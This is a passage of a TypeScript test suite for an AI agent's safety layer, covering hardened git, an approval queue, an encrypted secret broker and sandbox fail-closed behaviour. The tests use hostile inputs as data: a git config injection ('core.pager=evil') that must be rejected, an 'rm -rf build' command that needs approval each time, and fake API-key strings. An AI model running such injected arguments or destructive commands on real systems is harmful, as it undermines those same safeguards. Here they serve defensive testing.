  await withTempDir("capsa-git-", async (ws) => {
    const backend = new LinuxSandboxBackend();
    const handle = await backend.prepare(sandboxSpec(ws));
    const init = await backend.execute(handle, { argv: ["git", "init", "-q"], cwd: ws });
    assert.equal(init.exitCode, 0, init.stderr);

    const git = createHardenedGit({ sandbox: backend, handle, cwd: ws });
    const inside = await git.run(["rev-parse", "--is-inside-work-tree"]);
    assert.equal(inside.exitCode, 0, inside.stderr);
    assert.equal(inside.stdout.trim(), "true");
    assert.equal(handle.spec.env.GIT_CONFIG_NOSYSTEM, "1");
    assert.equal(handle.spec.env.GIT_TERMINAL_PROMPT, "0");

    const status = await git.run(["status", "--porcelain"]);
    assert.equal(status.exitCode, 0, status.stderr);
    await assert.rejects(() => git.run(["status", "-c", "core.pager=evil"]), GitArgError);
    await backend.cleanup(handle);
  });
});

// ---------------------------------------------------------------------------
// Approval queue
// ---------------------------------------------------------------------------

test("approval queue coalesces consecutive safe reads and tags agents", async () => {
  const queue = new ApprovalQueue();
  const req1 = approvalReq({ requestId: "apr_1", scopePattern: "read_file:src/**", args: { branchId: "br_1", role: "branch" } });
  const req2 = approvalReq({ requestId: "apr_2", scopePattern: "read_file:src/**" });
  const otherAgent = approvalReq({ requestId: "apr_3", agentId: "branch_2", scopePattern: "read_file:src/**" });

  const p1 = queue.enqueue(req1);
  const p2 = queue.enqueue(req2);
  const p3 = queue.enqueue(otherAgent);

  assert.equal(approvalTag(req1), "[main / br_1 / branch]");
  assert.equal(queue.pending().length, 2, "same-agent safe reads coalesce; other agents stay separate");
  const mainPending = queue.pendingForAgent("main");
  assert.equal(mainPending.length, 1);
  assert.equal(mainPending[0]!.coalescedCount, 2);
  assert.ok(queue.pausedAgents().includes("main"));
  assert.ok(queue.pausedAgents().includes("branch_2"));

  assert.equal(queue.approveOnce("apr_1"), true);
  const [d1, d2] = await Promise.all([p1, p2]);
  assert.equal(d1.decision, "allow_once");
  assert.equal(d1.requestId, "apr_1");
  assert.equal(d2.decision, "allow_once");
  assert.equal(d2.requestId, "apr_2");

  queue.denyWithReason("apr_3", "do not modify public interfaces");
  const d3: ApprovalDecision = await p3;
  assert.equal(d3.decision, "deny_with_reason");
  assert.equal(d3.reason, "do not modify public interfaces");
  assert.equal(queue.pausedAgents().length, 0);
  assert.equal(queue.pending().length, 0);
});

test("approval queue TTL grants expire and dangerous ops get no TTL", async () => {
  let nowMs = 1_000_000;
  const queue = new ApprovalQueue({ now: () => nowMs });

  // Safe request approved with TTL => session grant.
  const safe = approvalReq({ requestId: "safe_1", scopePattern: "read_file:src/**", allowTtl: true });
  const pSafe = queue.enqueue(safe);
  assert.equal(queue.approveTtl("safe_1", 5000), true);
  const dSafe = await pSafe;
  assert.equal(dSafe.decision, "allow_ttl");
  assert.equal(dSafe.ttlMs, 5000);

  // Subsequent same-agent scope resolves immediately from grant.
  const auto = await queue.enqueue(approvalReq({ requestId: "safe_2", scopePattern: "read_file:src/**" }));
  assert.equal(auto.decision, "allow_ttl");
  assert.equal(queue.pending().length, 0);

  // After expiry the request must ask again.
  nowMs += 6000;
  const expiredPromise = queue.enqueue(approvalReq({ requestId: "safe_3", scopePattern: "read_file:src/**" }));
  assert.equal(queue.pending().length, 1);
  assert.equal(queue.deny("safe_3", "expired test"), true);
  assert.equal((await expiredPromise).decision, "deny");

  // Dangerous op (allowTtl=false) approved with TTL is downgraded to allow_once and never grants.
  const dangerous = approvalReq({ requestId: "dan_1", toolName: "run_command", scopePattern: "run_command:rm -rf build", allowTtl: false });
  const pDanger = queue.enqueue(dangerous);
  assert.equal(queue.approveTtl("dan_1", 60000), true);
  const dDanger = await pDanger;
  assert.equal(dDanger.decision, "allow_once");
  assert.equal(dDanger.ttlMs, undefined);
  assert.equal(queue.activeGrant("main", dangerous.scopePattern), undefined);

  const againPromise = queue.enqueue(approvalReq({ requestId: "dan_2", toolName: "run_command", scopePattern: "run_command:rm -rf build", allowTtl: false }));
  assert.equal(queue.pending().length, 1, "dangerous op is asked again");
  queue.cancelAll("task cancelled");
  const again = await againPromise;
  assert.equal(again.decision, "deny");
  assert.equal(again.reason, "task cancelled");
  assert.equal(queue.pending().length, 0);
});

test("approval queue request timeout auto-denies", async () => {
  const queue = new ApprovalQueue({ defaultRequestTtlMs: 30 });
  const started = Date.now();
  const decision = await queue.enqueue(approvalReq({ requestId: "timeout_1" }), { requestTtlMs: 30 });
  assert.equal(decision.decision, "deny");
  assert.equal(decision.reason, "approval_timeout");
  assert.ok(Date.now() - started >= 20);
  assert.equal(queue.pending().length, 0);
  assert.equal(queue.history.at(-1)?.outcome, "timeout");
  assert.equal(queue.pausedAgents().length, 0);
});

// ---------------------------------------------------------------------------
// Secret broker
// ---------------------------------------------------------------------------

test("secret broker file fallback roundtrips with AES-256-GCM and 0600 permissions", async () => {
  await withTempDir("capsa-secrets-", async (dir) => {
    const storeDir = join(dir, "state");
    const broker = new SecretBroker({ dir: storeDir, service: "capsa" });
    assert.equal(broker.mode(), "file");

    await broker.setSecret("anthropic", "sk-ant-super-secret-value-123");
    await broker.setSecret("github", "ghp_supersecrettoken1234567890");
    assert.equal(await broker.getSecret("anthropic"), "sk-ant-super-secret-value-123");
    assert.equal(await broker.getSecret("missing"), null);
    assert.deepEqual((await broker.listSecrets()).sort(), ["anthropic", "github"]);
    assert.deepEqual(await broker.resolveScoped(["github", "missing"]), { github: "ghp_supersecrettoken1234567890" });

    const credsPath = join(storeDir, "credentials.enc");
    const keyPath = join(storeDir, "master.key");
    assert.equal(statSync(storeDir).mode & 0o777, 0o700);
    assert.equal(statSync(credsPath).mode & 0o777, 0o600);
    assert.equal(statSync(keyPath).mode & 0o777, 0o600);
    const raw = readFileSync(credsPath, "utf8");
    assert.ok(!raw.includes("sk-ant-super-secret-value-123"));
    assert.ok(!raw.includes("ghp_supersecrettoken1234567890"));
    const parsed = JSON.parse(raw) as { algorithm: string; entries: Record<string, { iv: string; tag: string; data: string }> };
    assert.equal(parsed.algorithm, "aes-256-gcm");
    assert.ok(parsed.entries.anthropic?.tag && parsed.entries.anthropic?.iv && parsed.entries.anthropic?.data);

    assert.equal(await broker.deleteSecret("github"), true);
    assert.equal(await broker.deleteSecret("github"), false);
    assert.deepEqual(await broker.listSecrets(), ["anthropic"]);

    // Tampered ciphertext fails authentication.
    const tampered = JSON.parse(readFileSync(credsPath, "utf8")) as { entries: Record<string, { data: string }> };
    tampered.entries.anthropic!.data = Buffer.from("tampered-data").toString("base64");
    writeFileSync(credsPath, JSON.stringify(tampered), { encoding: "utf8", mode: 0o600 });
    await assert.rejects(() => broker.getSecret("anthropic"), SecretStoreError);
  });
});

test("secret broker supports keyring abstraction and injected master keys", async () => {
  await withTempDir("capsa-secrets-keyring-", async (dir) => {
    const keyring = new MemoryKeyring();
    const broker = new SecretBroker({ dir: join(dir, "state"), keyring, service: "capsa" });
    assert.equal(broker.mode(), "keyring");
    await broker.setSecret("openai", "sk-test-1234567890abcdefghijklmnop");
    assert.equal(await broker.getSecret("openai"), "sk-test-1234567890abcdefghijklmnop");
    assert.deepEqual(await broker.listSecrets(), ["openai"]);
    assert.equal(await broker.deleteSecret("openai"), true);
    assert.equal(await broker.getSecret("openai"), null);
    assert.throws(() => readFileSync(join(dir, "state", "credentials.enc")), /ENOENT/);

    // Wrong master key cannot decrypt the file fallback.
    const keyDir = join(dir, "keyed");
    const key1 = Buffer.alloc(32, 1);
    const key2 = Buffer.alloc(32, 2);
    const b1 = new SecretBroker({ dir: keyDir, masterKey: key1 });
    await b1.setSecret("token", "value-to-protect");
    const b2 = new SecretBroker({ dir: keyDir, masterKey: key2 });
    await assert.rejects(() => b2.getSecret("token"), SecretStoreError);
    const b1again = new SecretBroker({ dir: keyDir, masterKey: key1 });
    assert.equal(await b1again.getSecret("token"), "value-to-protect");
  });
});

test("sandbox execute: stdin to an already-exited child does not crash on EPIPE", async () => {
  const ws = mkdtempSync(join(tmpdir(), "capsa-epipe-"));
  try {
    const sandbox = new LinuxSandboxBackend({ capabilities: { level: "limited", badge: "Limited", platform: "linux", missing: ["bwrap"] } });
    const handle = await sandbox.prepare({
      workspaceRoot: ws,
      readOnlyPaths: [],
      denyPaths: [],
      networkAllow: [],
      writePaths: [ws],
      maxOutputBytes: 1_000_000,
      timeoutMs: 5000,
      env: { PATH: "/usr/local/bin:/usr/bin:/bin" },
      readOnly: false,
    });
    // `exit 0` never reads stdin; the multi-megabyte write races its exit.
    const res = await sandbox.execute(handle, { argv: ["/bin/sh", "-c", "exit 0"], cwd: ws, stdin: "x".repeat(5_000_000), timeoutMs: 5000 });
    assert.equal(res.exitCode, 0);
    const echo = await sandbox.execute(handle, { argv: ["/bin/cat"], cwd: ws, stdin: "hello stdin", timeoutMs: 5000 });
    assert.equal(echo.stdout, "hello stdin");
    await sandbox.cleanup(handle);
  } finally {
    rmSync(ws, { recursive: true, force: true });
  }
});

test("strong sandbox bwrap runtime failure fails closed when required, or visibly degrades when allowed", async () => {
  const ws = mkdtempSync(join(tmpdir(), "capsa-sbx-degrade-"));
  try {
    const fakeBwrap = join(ws, "fake-bwrap.sh");
    writeFileSync(fakeBwrap, "#!/bin/sh\necho 'bwrap: loopback: Operation not permitted' >&2\nexit 1\n", "utf8");
    chmodSync(fakeBwrap, 0o755);

    const spec: SandboxSpec = {
      workspaceRoot: ws,
      readOnlyPaths: [],
      denyPaths: [],
      networkAllow: [],
      writePaths: [ws],
      maxOutputBytes: 64_000,
      timeoutMs: 5000,
      env: { PATH: "/usr/local/bin:/usr/bin:/bin" },
      readOnly: false,
    };

    // 1. Fail-closed (strong policy): bwrap runtime failure MUST reject with SandboxUnavailableError.
    const strictBackend = new LinuxSandboxBackend({
      capabilities: { level: "strong", badge: "Native Secure", platform: "linux", missing: [] },
      bwrapPath: fakeBwrap,
      failClosed: true,
    });
    const hStrict = await strictBackend.prepare(spec);
    await assert.rejects(
      () => strictBackend.execute(hStrict, { argv: ["/bin/echo", "hi"], cwd: ws, timeoutMs: 5000 }),
      SandboxUnavailableError,
    );
    await strictBackend.cleanup(hStrict);

    // 2. Degrade allowed: onDegrade fires and capabilities flip to Limited.
    const events: { reason: string; previousLevel: string; nextLevel: string }[] = [];
    const degradeBackend = new LinuxSandboxBackend({
      capabilities: { level: "strong", badge: "Native Secure", platform: "linux", missing: [] },
      bwrapPath: fakeBwrap,
      failClosed: false,
      onDegrade: (info) => events.push(info),
    });
    const hDeg = await degradeBackend.prepare(spec);
    const res = await degradeBackend.execute(hDeg, { argv: ["/bin/echo", "hi"], cwd: ws, timeoutMs: 5000 });
    assert.equal(res.exitCode, 1);
    assert.equal(events.length, 1);
    assert.equal(events[0]!.previousLevel, "strong");
    assert.equal(events[0]!.nextLevel, "limited");
    const capsAfter = await degradeBackend.capabilities();
    assert.equal(capsAfter.level, "limited");
    assert.equal(capsAfter.badge, "Limited");
    await degradeBackend.cleanup(hDeg);

    // 3. PolicyEngine: project layer cannot widen sandbox.mode or sandbox.allowDegrade.
    const engine = PolicyEngine.fromInputs({
      workspaceRoot: ws,
      user: { sandbox: { mode: "strong", allowDegrade: false } },
      project: { sandbox: { mode: "limited", allowDegrade: true } },
    });
    assert.equal(engine.resolved.sandbox.mode, "strong");
    assert.equal(engine.resolved.sandbox.allowDegrade, false);
    assert.ok(engine.resolved.warnings.some((w) => w.includes("sandbox.mode")));
    assert.ok(engine.resolved.warnings.some((w) => w.includes("sandbox.allowDegrade")));
  } finally {
    rmSync(ws, { recursive: true, force: true });
  }
});

test("LinuxSandboxBackend.spawnProcess refuses when requireStrong=true and sandbox is limited", async () => {
  const ws = mkdtempSync(join(tmpdir(), "capsa-sbx-mcp-"));
  try {
    const limited = new LinuxSandboxBackend({
      capabilities: { level: "limited", badge: "Limited", platform: "linux", missing: ["bwrap"] },
      failClosed: false,
    });
    const handle = await limited.prepare({
      workspaceRoot: ws,
      readOnlyPaths: [],
      denyPaths: [],
      networkAllow: [],
      writePaths: [],
      maxOutputBytes: 64_000,
      timeoutMs: 5000,
      env: { PATH: "/usr/local/bin:/usr/bin:/bin" },
      readOnly: true,
    });
    assert.throws(
      () => limited.spawnProcess(handle, { argv: ["/bin/cat"], cwd: ws, requireStrong: true }),
      SandboxUnavailableError,
    );
    await limited.cleanup(handle);
  } finally {
    rmSync(ws, { recursive: true, force: true });
  }
});
